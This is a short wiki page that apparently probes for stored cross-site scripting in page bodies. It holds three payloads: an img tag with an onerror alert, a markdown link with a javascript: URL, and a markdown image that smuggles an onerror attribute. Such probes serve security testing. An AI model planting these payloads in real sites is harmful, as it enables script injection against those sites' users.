# XSS Probe - Body Test

This page tests stored XSS in wiki page bodies.

<img src=x onerror=alert(document.domain)>

## Markdown link test

[xsslink](javascript:alert(1))

## Image tag test

![xssimg](x"onerror=alert(1)x)
